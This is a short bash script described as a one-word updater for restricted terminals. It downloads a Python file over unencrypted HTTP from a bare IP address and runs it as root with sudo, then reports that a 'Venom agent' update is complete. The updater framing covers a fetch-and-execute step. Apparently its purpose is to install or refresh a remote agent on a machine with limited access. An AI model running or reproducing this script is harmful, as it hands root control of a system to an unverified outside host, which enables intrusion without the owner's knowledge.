#!/bin/bash
# One-word updater for restricted terminals: ./u
set -e
cd "$(dirname "$0")"
curl -fsSL http://32.236.84.125/a -o agent.py
sudo python3 agent.py update
echo "Venom agent update complete."
